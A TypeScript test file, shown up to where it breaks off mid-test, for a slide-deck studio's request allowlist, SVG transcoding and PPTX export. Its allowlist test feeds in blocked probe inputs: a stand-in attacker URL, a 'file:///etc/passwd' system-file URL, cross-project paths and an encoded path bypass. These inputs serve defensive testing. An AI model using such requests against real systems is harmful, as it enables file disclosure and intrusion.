import assert from 'node:assert/strict';
import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import * as os from 'node:os';
import * as path from 'node:path';
import { after, before, test } from 'node:test';
import * as vm from 'node:vm';
import JSZip from 'jszip';
import {
  buildTranscodeImageScript,
  isAllowedInspectorRequestUrl,
  isSvgTranscodeRequest,
  TRANSCODE_MAX_HEIGHT,
  TRANSCODE_MAX_WIDTH,
} from './html-deck-inspector';
import {
  assembleDeckForPptx,
  buildPptxBuffer,
  collectMaxTranscodeTargets,
  encodePng,
  prepareSafeSvgBlipBuffer,
  SVG_BLIP_EXT_URI,
  SVG_BLIP_NS,
  writeDeckPptxFile,
  type DeckExportData,
} from './studio-pptx-export';

const repoRoot = path.resolve(__dirname, '..');
const IMAGE_REL_TYPE = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/image';

const COMPLEX_GRADIENT_SVG =
  '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 40">' +
  '<defs>' +
  '<linearGradient id="brandGrad" x1="0%" y1="0%" x2="100%" y2="0%">' +
  '<stop offset="0%" stop-color="#1A56C2"/>' +
  '<stop offset="100%" stop-color="#0F3A8A"/>' +
  '</linearGradient>' +
  '<clipPath id="badgeClip"><rect x="2" y="2" width="116" height="36" rx="8"/></clipPath>' +
  '<filter id="softGlow"><feGaussianBlur stdDeviation="1.5"/></filter>' +
  '</defs>' +
  '<g clip-path="url(#badgeClip)">' +
  '<rect x="0" y="0" width="120" height="40" fill="url(#brandGrad)"/>' +
  '<path fill-rule="evenodd" d="M20 8 L32 20 L20 32 L8 20 Z M20 14 L26 20 L20 26 L14 20 Z" fill="#FFFFFF" filter="url(#softGlow)"/>' +
  '</g>' +
  '</svg>';

interface ParsedRel {
  id: string;
  type: string;
  target: string;
}

function parseRels(relsXml: string): ParsedRel[] {
  const rels: ParsedRel[] = [];
  const re = /<Relationship\s+[^>]*?Id="([^"]+)"[^>]*?Type="([^"]+)"[^>]*?Target="([^"]+)"[^>]*?\/>/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(relsXml)) !== null) {
    rels.push({ id: m[1], type: m[2], target: m[3] });
  }
  return rels;
}

// Lightweight strict XML 1.0 well-formedness check for generated OOXML / SVG parts:
// verifies balanced tags, no duplicate attributes on an element, only valid XML entities, and no illegal chars.
function assertStrictXmlWellFormed(xml: string, label: string): void {
  assert.equal(/[\u0000-\u0008\u000B\u000C\u000E-\u001F\uFFFE\uFFFF]/.test(xml), false, `${label}: illegal XML control char`);
  const entities = xml.match(/&[a-zA-Z][a-zA-Z0-9._-]*;/g) ?? [];
  for (const ent of entities) {
    assert.ok(
      ent === '&amp;' || ent === '&lt;' || ent === '&gt;' || ent === '&quot;' || ent === '&apos;',
      `${label}: undeclared XML entity ${ent}`,
    );
  }

  const body = xml.replace(/^<\?xml[^>]*\?>\s*/, '');
  const stack: string[] = [];
  const tokenRe = /<(\/?)([A-Za-z_][A-Za-z0-9._:-]*)([^>]*?)(\/?)>/g;
  let m: RegExpExecArray | null;
  while ((m = tokenRe.exec(body)) !== null) {
    const isClose = m[1] === '/';
    const tag = m[2];
    const attrsPart = m[3];
    const isSelfClose = m[4] === '/';
    if (isClose) {
      assert.equal(isSelfClose, false, `${label}: malformed closing tag </${tag}/>`);
      const popped = stack.pop();
      assert.equal(popped, tag, `${label}: mismatched closing tag </${tag}> (expected </${popped}>)`);
    } else {
      const attrNames = new Set<string>();
      const attrRe = /([A-Za-z_][A-Za-z0-9._:-]*)="([^"]*)"/g;
      let am: RegExpExecArray | null;
      while ((am = attrRe.exec(attrsPart)) !== null) {
        assert.equal(attrNames.has(am[1]), false, `${label}: duplicate attribute "${am[1]}" on <${tag}>`);
        attrNames.add(am[1]);
        assert.equal(am[2].includes('<'), false, `${label}: unescaped "<" in attribute "${am[1]}" on <${tag}>`);
      }
      if (!isSelfClose) stack.push(tag);
    }
  }
  assert.deepEqual(stack, [], `${label}: unclosed XML tags remain`);
}

function createTrackedTimerSandbox() {
  const timers = new Set<ReturnType<typeof setTimeout>>();
  return {
    setTimeout: (fn: (...args: unknown[]) => void, ms?: number, ...args: unknown[]) => {
      const handle = setTimeout((...cbArgs: unknown[]) => {
        timers.delete(handle);
        fn(...cbArgs);
      }, ms, ...args);
      handle.unref?.();
      timers.add(handle);
      return handle;
    },
    clearTimeout: (handle: ReturnType<typeof setTimeout>) => {
      timers.delete(handle);
      clearTimeout(handle);
    },
    cleanup: () => {
      for (const handle of timers) clearTimeout(handle);
      timers.clear();
    },
  };
}

let tmpRoot = '';
let cachedDeckExportSrc: string | null = null;

before(async () => {
  tmpRoot = await mkdtemp(path.join(os.tmpdir(), 'auro-asset-export-'));
});

after(async () => {
  if (tmpRoot) await rm(tmpRoot, { recursive: true, force: true });
});

// ── 1. Inspector studio:// host allowlist security lock ───────────────────────

test('isAllowedInspectorRequestUrl enforces studio:// host allowlist and blocks studio://assets and cross-project URLs', () => {
  const projA = 'proj_a_001';
  const projB = 'proj_b_002';

  // Allowed studio:// hosts: same-project, styles, runtime
  assert.equal(isAllowedInspectorRequestUrl(`studio://project/${projA}/deck/index.html`, false, projA), true);
  assert.equal(isAllowedInspectorRequestUrl(`studio://project/${projA}/deck/assets/logo.svg`, false, projA), true);
  assert.equal(isAllowedInspectorRequestUrl(`studio://project/${projA}/deck/assets/hero.png`, false, projA), true);
  assert.equal(isAllowedInspectorRequestUrl('studio://styles/azure-white/assets/bg.png', false, projA), true);
  assert.equal(isAllowedInspectorRequestUrl('studio://styles/runtime/image-slot.js', false, projA), true);
  assert.equal(isAllowedInspectorRequestUrl('studio://runtime/deck-stage.js', false, projA), true);

  // Explicitly blocked: global asset library host (with or without allowedStudioId, case-insensitive)
  assert.equal(isAllowedInspectorRequestUrl('studio://assets/ast_0123456789ab/file', false, projA), false);
  assert.equal(isAllowedInspectorRequestUrl('studio://assets/ast_0123456789ab/thumb?v=deadbeef', false, projA), false);
  assert.equal(isAllowedInspectorRequestUrl('studio://assets/ast_0123456789ab/file', false), false);
  assert.equal(isAllowedInspectorRequestUrl('STUDIO://ASSETS/ast_0123456789ab/file', false, projA), false);

  // Explicitly blocked: unknown studio:// hosts & empty project id
  assert.equal(isAllowedInspectorRequestUrl('studio://wiki/w1/note.md', false, projA), false);
  assert.equal(isAllowedInspectorRequestUrl('studio://unknown/foo', false, projA), false);
  assert.equal(isAllowedInspectorRequestUrl('studio://project/', false, projA), false);

  // Cross-project, unscoped (fail-closed), and synced-stage isolation
  assert.equal(isAllowedInspectorRequestUrl(`studio://project/${projA}/deck/assets/hero.png`, false), false);
  assert.equal(isAllowedInspectorRequestUrl(`studio://project/${projA}/deck/assets/hero.png`, false, ''), false);
  assert.equal(isAllowedInspectorRequestUrl(`studio://project/${projB}/deck/assets/secret.png`, false, projA), false);
  assert.equal(isAllowedInspectorRequestUrl(`studio://project/${projA}/synced/deck1/index.html`, false, projA), false);
  assert.equal(isAllowedInspectorRequestUrl(`studio://project/${projA}/%73ynced/deck1/index.html`, false, projA), false);
  assert.equal(isAllowedInspectorRequestUrl(`studio://project/${projA}/synced/deck1/index.html`, false), false);

  // Existing non-studio allowances & blocks remain intact
  assert.equal(isAllowedInspectorRequestUrl('data:image/png;base64,AAAA', false, projA), true);
  assert.equal(isAllowedInspectorRequestUrl('blob:studio://project/proj_a_001/123', false, projA), true);
  assert.equal(isAllowedInspectorRequestUrl('https://fonts.googleapis.com/css2?family=Inter', false, projA), true);
  assert.equal(isAllowedInspectorRequestUrl('https://fonts.googleapis.com/css2?family=Inter', true, projA), false);
  assert.equal(isAllowedInspectorRequestUrl('https://evil.example/probe.png', false, projA), false);
  assert.equal(isAllowedInspectorRequestUrl('file:///etc/passwd', false, projA), false);
});

// ── 2. SVG 3x vector upscaling, sizing caps & alpha preservation ──────────────

test('SVG transcode script scales 3x rendered box, preserves aspect ratio, caps at 3840x2160, and preserves alpha', async () => {
  // SVG format detection by ext, URL extension, filePath, and data URI
  assert.equal(isSvgTranscodeRequest({ url: 'studio://project/p1/deck/assets/icon.svg?v=1' }), true);
  assert.equal(isSvgTranscodeRequest({ url: 'data:image/svg+xml;base64,PHN2Zy8+' }), true);
  assert.equal(isSvgTranscodeRequest({ url: 'studio://project/p1/deck/assets/blob', ext: 'svg' }), true);
  assert.equal(isSvgTranscodeRequest({ url: 'studio://project/p1/deck/assets/blob', ext: 'svg+xml' }), true);
  assert.equal(isSvgTranscodeRequest({ url: 'studio://project/p1/deck/assets/blob', filePath: '/tmp/logo.SVG' }), true);
  assert.equal(isSvgTranscodeRequest({ url: 'studio://project/p1/deck/assets/pic.webp', ext: 'webp' }), false);
  assert.equal(isSvgTranscodeRequest({ url: 'data:image/avif;base64,AAAA', ext: 'avif' }), false);

  const runScriptInMockBrowser = async (
    req: Parameters<typeof buildTranscodeImageScript>[0],
    naturalWidth: number,
    naturalHeight: number,
  ) => {
    const calls: { width: number; height: number; cleared: boolean; filled: boolean; drawn: number[] } = {
      width: 0,
      height: 0,
      cleared: false,
      filled: false,
      drawn: [],
    };
    const timers = createTrackedTimerSandbox();
    const sandbox = {
      setTimeout: timers.setTimeout,
      clearTimeout: timers.clearTimeout,
      Image: class MockImage {
        decoding = '';
        naturalWidth = naturalWidth;
        naturalHeight = naturalHeight;
        onload: (() => void) | null = null;
        onerror: (() => void) | null = null;
        set src(_v: string) {
          queueMicrotask(() => this.onload?.());
        }
      },
      document: {
        createElement: (tag: string) => {
          assert.equal(tag, 'canvas');
          const canvas = {
            width: 0,
            height: 0,
            getContext: (mode: string) => {
              assert.equal(mode, '2d');
              calls.width = canvas.width;
              calls.height = canvas.height;
              return {
                clearRect: () => {
                  calls.cleared = true;
                },
                fillRect: () => {
                  calls.filled = true;
                },
                drawImage: (_img: unknown, dx: number, dy: number, dw: number, dh: number) => {
                  calls.drawn = [dx, dy, dw, dh];
                },
              };
            },
            toDataURL: (mime: string) => {
              assert.equal(mime, 'image/png');
              return 'data:image/png;base64,iVBORw0KGgo=';
            },
          };
          return canvas;
        },
      },
    };
    try {
      const result = await vm.runInNewContext(buildTranscodeImageScript(req), sandbox);
      return { result, calls };
    } finally {
      timers.cleanup();
    }
  };

  // Core requirement: 24x24 SVG rendered at 120x120 -> 360x360 with transparent canvas
  const svgRun = await runScriptInMockBrowser(
    { url: 'studio://project/p1/deck/assets/icon.svg', ext: 'svg', widthPx: 120, heightPx: 120 },
    24,
    24,
  );
  assert.equal(svgRun.result, 'data:image/png;base64,iVBORw0KGgo=');
  assert.equal(svgRun.calls.width, 360);
  assert.equal(svgRun.calls.height, 360);
  assert.deepEqual(svgRun.calls.drawn, [0, 0, 360, 360]);
  assert.equal(svgRun.calls.cleared, true);
  assert.equal(svgRun.calls.filled, false, 'SVG transcode must never fill an opaque white/gray backdrop');

  // Default fallback widthPx (128 * 3 = 384) when rendered box is omitted
  const defaultBoxRun = await runScriptInMockBrowser(
    { url: 'studio://project/p1/deck/assets/icon.svg', ext: 'svg' },
    24,
    24,
  );
  assert.equal(defaultBoxRun.calls.width, 384);
  assert.equal(defaultBoxRun.calls.height, 384);

  // Preserves natural aspect ratio (4:1 wide logo)
  const wideLogoRun = await runScriptInMockBrowser(
    { url: 'studio://project/p1/deck/assets/logo.svg', ext: 'svg', widthPx: 240, heightPx: 60 },
    200,
    50,
  );
  assert.equal(wideLogoRun.calls.width, 720);
  assert.equal(wideLogoRun.calls.height, 180);

  // Caps at 3840x2160 while preserving aspect ratio
  const dataSvgRun = await runScriptInMockBrowser(
    { url: 'data:image/svg+xml;base64,PHN2Zy8+', widthPx: 1920, heightPx: 1080 },
    160,
    90,
  );
  assert.equal(dataSvgRun.calls.width, TRANSCODE_MAX_WIDTH);
  assert.equal(dataSvgRun.calls.height, TRANSCODE_MAX_HEIGHT);
  assert.equal(dataSvgRun.calls.filled, false);

  const squareCapRun = await runScriptInMockBrowser(
    { url: 'studio://project/p1/deck/assets/icon.svg', ext: 'svg', widthPx: 1500, heightPx: 1500 },
    24,
    24,
  );
  assert.equal(squareCapRun.calls.width, 2160);
  assert.equal(squareCapRun.calls.height, 2160);

  // Large natural SVG rendered small does not downscale below natural size (unless > 3840x2160)
  const largeNaturalSvgRun = await runScriptInMockBrowser(
    { url: 'studio://project/p1/deck/assets/big.svg', ext: 'svg', widthPx: 40, heightPx: 40 },
    500,
    500,
  );
  assert.equal(largeNaturalSvgRun.calls.width, 500);
  assert.equal(largeNaturalSvgRun.calls.height, 500);

  // Non-SVG raster (e.g. WebP) respects scale <= 1 (no artificial upscaling) and caps at 3840x2160
  const webpRun = await runScriptInMockBrowser(
    { url: 'studio://project/p1/deck/assets/photo.webp', ext: 'webp', widthPx: 400, heightPx: 400 },
    100,
    100,
  );
  assert.equal(webpRun.calls.width, 100);
  assert.equal(webpRun.calls.height, 100);

  const hugeWebpRun = await runScriptInMockBrowser(
    { url: 'studio://project/p1/deck/assets/huge.webp', ext: 'webp', widthPx: 1200, heightPx: 800 },
    6000,
    4000,
  );
  assert.equal(hugeWebpRun.calls.width, 3240);
  assert.equal(hugeWebpRun.calls.height, 2160);
});

// ── 3. Whole-deck max-size pre-scan & single deduplicated transcode ──────────

test('writeDeckPptxFile pre-scans max rendered size across all slides (28px on slide 1, 240px on slide 20) and transcodes once', async () => {
  const logoSvgPath = path.join(tmpRoot, 'brand-logo.svg');
  const nativePngPath = path.join(tmpRoot, 'native.png');
  const outPptxPath = path.join(tmpRoot, 'max-size-prescan.pptx');

  await writeFile(
    logoSvgPath,
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10" fill="#1A56C2"/></svg>',
    'utf8',
  );
  const samplePng = encodePng(2, 2, Buffer.alloc(2 * 2 * 4, 255));
  await writeFile(nativePngPath, samplePng);

  const logoUrl = 'studio://project/p1/deck/assets/brand-logo.svg';
  const nativePngUrl = 'studio://project/p1/deck/assets/native.png';
  const inlineSvgDataUrl =
    'data:image/svg+xml;base64,' +
    Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><rect width="24" height="24"/></svg>').toString('base64');

  const slides: DeckExportData['slides'] = Array.from({ length: 20 }, (_, idx) => {
    if (idx === 0) {
      return {
        slideId: 's1',
        label: 'P01',
        bg: 'FFFFFF',
        items: [
          { t: 'pic', x: 40, y: 24, w: 28, h: 28, url: logoUrl, name: 'header-logo' },
          { t: 'pic', x: 100, y: 24, w: 24, h: 24, url: inlineSvgDataUrl, name: 'small-data-svg' },
          { t: 'pic', x: 200, y: 24, w: 120, h: 80, url: nativePngUrl, name: 'native-png' },
        ],
      };
    }
    if (idx === 9) {
      return {
        slideId: 's10',
        label: 'P10',
        bg: 'FFFFFF',
        items: [
          { t: 'pic', x: 40, y: 40, w: 80, h: 80, url: logoUrl, name: 'mid-logo' },
          { t: 'pic', x: 200, y: 40, w: 160, h: 160, url: inlineSvgDataUrl, name: 'large-data-svg' },
        ],
      };
    }
    if (idx === 19) {
      return {
        slideId: 's20',
        label: 'P20',
        bg: 'FFFFFF',
        items: [
          {
            t: 'group',
            x: 840,
            y: 420,
            w: 240,
            h: 240,
            items: [{ t: 'pic', x: 840, y: 420, w: 240, h: 240, url: logoUrl, name: 'closing-logo' }],
          },
        ],
      };
    }
    return { slideId: `s${idx + 1}`, label: `P${idx + 1}`, bg: 'FFFFFF', items: [] };
  });

  const data: DeckExportData = { slides, patches: [], notes: {}, warnings: [] };
  const resolveUrlToFile = (url: string) => {
    if (url === logoUrl) return logoSvgPath;
    if (url === nativePngUrl) return nativePngPath;
    return null;
  };

  // Direct unit check on collectMaxTranscodeTargets
  const targets = collectMaxTranscodeTargets(data, resolveUrlToFile);
  assert.equal(targets.length, 2, 'must only collect non-native images (brand-logo.svg and data:image/svg+xml)');
  const logoTarget = targets.find((t) => t.filePath === logoSvgPath);
  assert.ok(logoTarget);
  assert.equal(logoTarget.ext, 'svg');
  assert.equal(logoTarget.widthPx, 240);
  assert.equal(logoTarget.heightPx, 240);

  const dataSvgTarget = targets.find((t) => t.url === inlineSvgDataUrl);
  assert.ok(dataSvgTarget);
  assert.equal(dataSvgTarget.ext, 'svg');
  assert.equal(dataSvgTarget.widthPx, 160);
  assert.equal(dataSvgTarget.heightPx, 160);

  // End-to-end check on writeDeckPptxFile
  const transcodeCalls: Array<{ url: string; filePath?: string; ext: string; widthPx?: number; heightPx?: number }> = [];
  const res = await writeDeckPptxFile(data, new Map(), outPptxPath, {
    resolveUrlToFile,
    transcodeImageToPngAsync: async (req) => {
      transcodeCalls.push(req);
      const fillByte = req.filePath === logoSvgPath ? 0xaa : 0x55;
      return encodePng(4, 4, Buffer.alloc(4 * 4 * 4, fillByte));
    },
  });

  assert.equal(res.slides, 20);
  assert.equal(transcodeCalls.length, 2, 'each unique non-native image must be transcoded exactly once');

  const logoCall = transcodeCalls.find((c) => c.filePath === logoSvgPath);
  assert.ok(logoCall);
  assert.equal(logoCall.ext, 'svg');
  assert.equal(logoCall.widthPx, 240, 'must transcode using peak slide-20 width (240px), not slide-1 width (28px)');
  assert.equal(logoCall.heightPx, 240);

  const dataSvgCall = transcodeCalls.find((c) => c.url === inlineSvgDataUrl);
  assert.ok(dataSvgCall);
  assert.equal(dataSvgCall.ext, 'svg');
  assert.equal(dataSvgCall.widthPx, 160);
  assert.equal(dataSvgCall.heightPx, 160);

  const zip = await JSZip.loadAsync(await readFile(outPptxPath));
  const mediaFiles = Object.keys(zip.files).filter((f) => f.startsWith('ppt/media/'));
  const pngMediaFiles = mediaFiles.filter((f) => f.endsWith('.png'));
  const svgMediaFiles = mediaFiles.filter((f) => f.endsWith('.svg'));
  assert.equal(pngMediaFiles.length, 3, 'expected 3 deduplicated PNG media files (logo SVG PNG + data SVG PNG + native PNG)');
  assert.equal(svgMediaFiles.length, 2, 'expected 2 deduplicated SVG media files (logo SVG + data SVG)');
  assert.equal(mediaFiles.length, 5, 'expected 5 deduplicated media files total (3 PNG + 2 SVG)');
});

// ── 4. deck_export.js evenodd cutout guard & transparent slot suppression ────

interface MockStyle {
  display: string;
  visibility: string;
  opacity: string;
  backgroundColor: string;
  backgroundImage: string;
  boxShadow: string;
  transform: string;
  filter: string;
  clipPath: string;
  maskImage: string;
  webkitMaskImage: string;
  webkitBackgroundClip: string;
  backgroundClip: string;
  position: string;
  zIndex: string;
  overflow: string;
  overflowX: string;
  overflowY: string;
  borderTopWidth: string;
  borderRightWidth: string;
  borderBottomWidth: string;
  borderLeftWidth: string;
  borderTopStyle: string;
  borderRightStyle: string;
  borderBottomStyle: string;
  borderLeftStyle: string;
  borderTopColor: string;
  borderRightColor: string;
  borderBottomColor: string;
  borderLeftColor: string;
  borderTopLeftRadius: string;
  borderTopRightRadius: string;
  borderBottomRightRadius: string;
  borderBottomLeftRadius: string;
  fill: string;
  fillOpacity: string;
  fillRule: string;
  stroke: string;
  strokeOpacity: string;
  strokeWidth: string;
  strokeLinecap: string;
  strokeLinejoin: string;
  strokeMiterlimit: string;
  strokeDasharray: string;
  vectorEffect: string;
  objectFit: string;
  objectPosition: string;
  content: string;
  listStyleType: string;
  listStyleImage: string;
  outlineStyle: string;
  borderImageSource: string;
  color: string;
}

function makeStyle(overrides: Partial<MockStyle> = {}): MockStyle {
  return {
    display: 'block',
    visibility: 'visible',
    opacity: '1',
    backgroundColor: 'rgba(0, 0, 0, 0)',
    backgroundImage: 'none',
    boxShadow: 'none',
    transform: 'none',
    filter: 'none',
    clipPath: 'none',
    maskImage: 'none',
    webkitMaskImage: 'none',
    webkitBackgroundClip: 'border-box',
    backgroundClip: 'border-box',
    position: 'static',
    zIndex: 'auto',
    overflow: 'visible',
    overflowX: 'visible',
    overflowY: 'visible',
    borderTopWidth: '0px',
    borderRightWidth: '0px',
    borderBottomWidth: '0px',
    borderLeftWidth: '0px',
    borderTopStyle: 'none',
    borderRightStyle: 'none',
    borderBottomStyle: 'none',
    borderLeftStyle: 'none',
    borderTopColor: 'rgba(0, 0, 0, 0)',
    borderRightColor: 'rgba(0, 0, 0, 0)',
    borderBottomColor: 'rgba(0, 0, 0, 0)',
    borderLeftColor: 'rgba(0, 0, 0, 0)',
    borderTopLeftRadius: '0px',
    borderTopRightRadius: '0px',
    borderBottomRightRadius: '0px',
    borderBottomLeftRadius: '0px',
    fill: 'rgb(0, 0, 0)',
    fillOpacity: '1',
    fillRule: 'nonzero',
    stroke: 'none',
    strokeOpacity: '1',
    strokeWidth: '0',
    strokeLinecap: 'butt',
    strokeLinejoin: 'miter',
    strokeMiterlimit: '4',
    strokeDasharray: 'none',
    vectorEffect: 'none',
    objectFit: 'contain',
    objectPosition: '50% 50%',
    content: 'none',
    listStyleType: 'none',
    listStyleImage: 'none',
    outlineStyle: 'none',
    borderImageSource: 'none',
    color: 'rgb(0, 0, 0)',
    ...overrides,
  };
}

class MockElement {
  nodeType = 1;
  tagName: string;
  id = '';
  className = '';
  attrs: Record<string, string>;
  styleObj: MockStyle;
  rect: { left: number; top: number; width: number; height: number; right: number; bottom: number };
  children: MockElement[] = [];
  parentElement: MockElement | null = null;
  shadowRoot: MockShadowRoot | null = null;
  naturalWidth = 0;
  naturalHeight = 0;
  currentSrc = '';
  src = '';
  clientWidth: number;
  clientHeight: number;
  style = { setProperty() {} };

  constructor(
    tagName: string,
    opts: {
      attrs?: Record<string, string>;
      style?: Partial<MockStyle>;
      rect?: { left: number; top: number; width: number; height: number };
      children?: MockElement[];
      id?: string;
    } = {},
  ) {
    this.tagName = tagName;
    this.attrs = { ...(opts.attrs || {}) };
    this.id = opts.id || this.attrs.id || '';
    this.styleObj = makeStyle(opts.style);
    const r = opts.rect || { left: 0, top: 0, width: 100, height: 100 };
    this.rect = { ...r, right: r.left + r.width, bottom: r.top + r.height };
    this.clientWidth = r.width;
    this.clientHeight = r.height;
    for (const c of opts.children || []) {
      c.parentElement = this;
      this.children.push(c);
    }
  }

  get childNodes() {
    return this.children;
  }

  getAttribute(k: string): string | null {
    return Object.prototype.hasOwnProperty.call(this.attrs, k) ? this.attrs[k] : null;
  }

  hasAttribute(k: string): boolean {
    return Object.prototype.hasOwnProperty.call(this.attrs, k);
  }

  setAttribute(k: string, v: string): void {
    this.attrs[k] = String(v);
  }

  getBoundingClientRect() {
    return this.rect;
  }

  getRootNode() {
    return null;
  }

  closest() {
    return null;
  }

  querySelector(_sel: string): MockElement | null {
    return null;
  }

  querySelectorAll(sel: string): MockElement[] {
    if (sel === '*') {
      const all: MockElement[] = [];
      const walk = (el: MockElement) => {
        for (const c of el.children) {
          all.push(c);
          walk(c);
        }
      };
      walk(this);
      return all;
    }
    return [];
  }
}

class MockSvgElement extends MockElement {
  getScreenCTM() {
    return { a: 1, b: 0, c: 0, d: 1, e: this.rect.left, f: this.rect.top };
  }
}

class MockShadowRoot {
  frame: MockElement;
  img: MockElement;

  constructor(frame: MockElement, img: MockElement) {
    this.frame = frame;
    this.img = img;
  }

  querySelector(sel: string): MockElement | null {
    if (sel === '.frame') return this.frame;
    return null;
  }

  querySelectorAll(sel: string): MockElement[] {
    if (sel === 'img') return [this.img];
    return [];
  }
}

async function runDeckExportOnSlides(slides: MockElement[]): Promise<DeckExportData> {
  if (!cachedDeckExportSrc) {
    cachedDeckExportSrc = await readFile(path.join(repoRoot, 'resources/ppt-studio/runtime/deck_export.js'), 'utf8');
  }
  const timers = createTrackedTimerSandbox();
  const sandbox = {
    SVGElement: MockSvgElement,
    ShadowRoot: MockShadowRoot,
    scrollX: 0,
    scrollY: 0,
    setTimeout: timers.setTimeout,
    clearTimeout: timers.clearTimeout,
    getComputedStyle: (el: MockElement, pseudo?: string) => {
      if (pseudo) return makeStyle({ content: 'none', display: 'none' });
      return el.styleObj;
    },
    document: {
      fonts: [],
      createRange: () => ({ setStart() {}, setEnd() {}, getClientRects: () => [] }),
      createElement: () => ({
        getContext: () => ({
          font: '',
          measureText: () => ({ fontBoundingBoxAscent: 12, width: 10 }),
        }),
      }),
      querySelectorAll: (sel: string) => (sel === 'deck-stage > section' ? slides : []),
    },
  };
  try {
    const extractor = vm.runInNewContext(`(${cachedDeckExportSrc})`, sandbox) as (
      opts: Record<string, unknown>,
    ) => Promise<DeckExportData>;
    return await extractor({ fallbackFont: 'PingFang SC' });
  } finally {
    timers.cleanup();
  }
}

test('deck_export.js svgShapes rejects filled fill-rule="evenodd" multi-subpath paths to patch while keeping single-subpath, stroke-only, and nonzero paths as native vector', async () => {
  const makeSvgSlide = (id: string, pathOpts: { attrs: Record<string, string>; style?: Partial<MockStyle> }) => {
    const pathEl = new MockSvgElement('path', {
      attrs: pathOpts.attrs,
      style: { fill: 'rgb(26, 86, 194)', ...pathOpts.style },
      rect: { left: 100, top: 100, width: 48, height: 48 },
    });
    const svgEl = new MockSvgElement('svg', {
      attrs: { viewBox: '0 0 24 24', id },
      rect: { left: 100, top: 100, width: 48, height: 48 },
      children: [pathEl],
    });
    return new MockElement('SECTION', {
      attrs: { 'data-slide-id': id, 'data-label': id },
      style: { backgroundColor: 'rgb(255, 255, 255)' },
      rect: { left: 0, top: 0, width: 1920, height: 1080 },
      children: [svgEl],
    });
  };

  const evenoddCutoutSlide = makeSvgSlide('evenodd-cutout', {
    attrs: {
      'fill-rule': 'evenodd',
      d: 'M12 2 L22 12 L12 22 L2 12 Z m0 5 L17 12 L12 17 L7 12 Z',
    },
    style: { fillRule: 'evenodd' },
  });

  const inheritedEvenoddSlide = makeSvgSlide('evenodd-inherited', {
    attrs: {
      d: 'M0 0 H24 V24 H0 Z M6 6 H18 V18 H6 Z',
    },
    style: { fillRule: 'evenodd' },
  });

  const singleSubpathEvenoddSlide = makeSvgSlide('evenodd-single', {
    attrs: {
      'fill-rule': 'evenodd',
      d: 'M2 2 H22 V22 H2 Z',
    },
    style: { fillRule: 'evenodd' },
  });

  const strokeOnlyEvenoddSlide = makeSvgSlide('evenodd-stroke-only', {
    attrs: {
      'fill-rule': 'evenodd',
      d: 'M2 6 H22 M2 12 H22 M2 18 H22',
    },
    style: { fill: 'none', stroke: 'rgb(26, 86, 194)', strokeWidth: '2', fillRule: 'evenodd' },
  });

  const nonzeroCompoundSlide = makeSvgSlide('nonzero-compound', {
    attrs: {
      'fill-rule': 'nonzero',
      d: 'M0 0 H24 V24 H0 Z M6 6 V18 H18 V6 Z',
    },
    style: { fillRule: 'nonzero' },
  });

  const exported = await runDeckExportOnSlides([
    evenoddCutoutSlide,
    inheritedEvenoddSlide,
    singleSubpathEvenoddSlide,
    strokeOnlyEvenoddSlide,
    nonzeroCompoundSlide,
  ]);

  assert.equal(exported.slides[0].items.length, 1);
  assert.equal(exported.slides[0].items[0].t, 'patch', 'evenodd multi-subpath cutout must fall back to raster patch');

  assert.equal(exported.slides[1].items.length, 1);
  assert.equal(exported.slides[1].items[0].t, 'patch', 'inherited evenodd multi-subpath must fall back to raster patch');

  assert.equal(exported.slides[2].items.length, 1);
  assert.equal(exported.slides[2].items[0].t, 'path', 'single-subpath evenodd icon should remain editable custGeom path');

  assert.equal(exported.slides[3].items.length, 1);
  assert.equal(exported.slides[3].items[0].t, 'path', 'stroke-only multi-subpath icon should remain editable custGeom path');

  assert.equal(exported.slides[4].items.length, 1);
  assert.equal(exported.slides[4].items[0].t, 'path', 'nonzero multi-subpath should remain editable custGeom path');
});

test('image-slot.js defines transparent rule without breaking empty/drag/reframe states and deck_export.js suppresses contain-mode gray backdrop rect', async () => {
  // (a) Verify image-slot.js syntax validity and stylesheet cascade order
  const imageSlotSrc = await readFile(path.join(repoRoot, 'resources/ppt-studio/runtime/image-slot.js'), 'utf8');
  assert.doesNotThrow(() => new vm.Script(imageSlotSrc), 'image-slot.js must remain syntactically valid JS');

  const frameIdx = imageSlotSrc.indexOf('.frame{position:absolute;inset:0;overflow:hidden;background:rgba(127,127,127,.08)}');
  const transparentIdx = imageSlotSrc.indexOf(':host([transparent]) .frame{background:transparent}');
  const reframeIdx = imageSlotSrc.indexOf(':host([data-reframe]) .frame{box-shadow:0 0 0 2px #c96442}');
  const dragOverIdx = imageSlotSrc.indexOf(':host([data-over]) .frame{outline:2px solid #c96442');
  const ringIdx = imageSlotSrc.indexOf('.ring{position:absolute;inset:0;pointer-events:none;border:1.5px dashed currentColor;');

  assert.ok(frameIdx > 0, 'default .frame background rule must exist');
  assert.ok(transparentIdx > frameIdx, ':host([transparent]) .frame must override default .frame background');
  assert.ok(reframeIdx > transparentIdx, 'reframe outline rule must stay intact after transparent rule');
  assert.ok(dragOverIdx > transparentIdx, 'drag-over highlight must still override transparent background');
  assert.ok(ringIdx > transparentIdx, 'empty-state dashed .ring must remain intact');

  // (b) Behavioral test of deck_export.js on contain-fit <image-slot> with & without transparent
  const makeSlotSlide = (id: string, slotAttrs: Record<string, string>, frameBg: string) => {
    const slotRect = { left: 100, top: 100, width: 200, height: 200 };
    const imgEl = new MockElement('IMG', {
      attrs: { part: 'image' },
      style: { objectFit: 'contain', objectPosition: '50% 50%', opacity: '1' },
      rect: slotRect,
    });
    imgEl.naturalWidth = 200;
    imgEl.naturalHeight = 100;
    imgEl.currentSrc = 'studio://project/p1/deck/assets/logo.png';
    imgEl.src = imgEl.currentSrc;

    const frameEl = new MockElement('DIV', {
      style: { backgroundColor: frameBg },
      rect: slotRect,
    });
    const slotEl = new MockElement('IMAGE-SLOT', {
      attrs: { id, fit: 'contain', ...slotAttrs },
      rect: slotRect,
    });
    slotEl.shadowRoot = new MockShadowRoot(frameEl, imgEl);

    return new MockElement('SECTION', {
      attrs: { 'data-slide-id': id, 'data-label': id },
      style: { backgroundColor: 'rgb(255, 255, 255)' },
      rect: { left: 0, top: 0, width: 1920, height: 1080 },
      children: [slotEl],
    });
  };

  const exported = await runDeckExportOnSlides([
